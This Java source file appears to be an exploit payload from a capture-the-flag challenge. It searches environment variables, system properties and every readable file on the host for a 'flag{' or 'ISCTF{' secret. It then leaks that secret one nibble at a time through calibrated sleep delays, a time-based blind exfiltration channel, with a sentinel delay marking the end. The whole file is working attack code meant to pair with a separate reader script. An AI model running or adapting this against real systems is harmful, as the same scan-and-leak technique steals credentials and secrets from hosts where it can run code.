import java.io.*;
import java.nio.file.*;
import java.nio.file.attribute.BasicFileAttributes;
import java.util.*;

public class Scan {
    // 时间盲注档距参数（必须与 flagread.py / ScanEnv.java 保持一致）
    static final long BASE_MS = 3000L;       // 基础延时
    static final long STEP_MS = 600L;        // 每档间距：原 300ms，加大以抗抖动
    static final long SENTINEL_MS = 15000L;  // 哨兵：必须 > BASE_MS + 15*STEP_MS = 12000
    static final int IDX = 0;   // 半字节序号：偶数=低4位, 奇数=高4位（两发一个 ASCII 字符）

    public static void open() {
        final String[] found = { null };
        long t0 = System.nanoTime();

        // 1) 环境变量 + 系统属性
        for (String v : System.getenv().values()) check(v, found);
        for (String k : System.getProperties().stringPropertyNames())
            check(System.getProperty(k), found);

        // 2) 文件（ENV 没命中才扫）
        if (found[0] == null) {
            try {
                Files.walkFileTree(Paths.get("/"), new SimpleFileVisitor<Path>() {
                    @Override
                    public FileVisitResult preVisitDirectory(Path d, BasicFileAttributes a) {
                        String s = d.toString();
                        if (s.startsWith("/proc") || s.startsWith("/sys") || s.startsWith("/dev"))
                            return FileVisitResult.SKIP_SUBTREE;
                        return FileVisitResult.CONTINUE;
                    }
                    @Override
                    public FileVisitResult visitFile(Path p, BasicFileAttributes a) {
                        if (a.size() > 500000) return FileVisitResult.CONTINUE;
                        try {
                            check(new String(Files.readAllBytes(p), "UTF-8"), found);
                        } catch (Throwable t) {}
                        return found[0] != null ? FileVisitResult.TERMINATE : FileVisitResult.CONTINUE;
                    }
                });
            } catch (Throwable t) {}
        }

        long scanMs = (System.nanoTime() - t0) / 1000000L;

        try {
            // 按 ASCII 半字节编码：偶数 IDX 取字符低4位，奇数取高4位，两发拼一个字符
            if (found[0] == null || IDX / 2 >= found[0].length()) {
                Thread.sleep(SENTINEL_MS); return;    // 读完哨兵
            }
            int ch = found[0].charAt(IDX / 2);
            int nib = (IDX % 2 == 0) ? (ch & 15) : ((ch >> 4) & 15);
            // 扣除 scanMs：让总耗时稳定在 BASE_MS + STEP_MS*nib，消除扫描耗时抖动
            long rest = BASE_MS + STEP_MS * nib - scanMs;
            if (rest > 0) Thread.sleep(rest);
        } catch (Throwable t) {}
    }

    static void check(String s, String[] out) {
        if (s == null || out[0] != null) return;
        int i = s.indexOf("ISCTF{");
        if (i < 0) i = s.toLowerCase().indexOf("flag{");
        if (i >= 0) out[0] = s.substring(i);   // 指向完整值开头（含 flag{ / ISCTF{ 和结尾 }）
    }
}
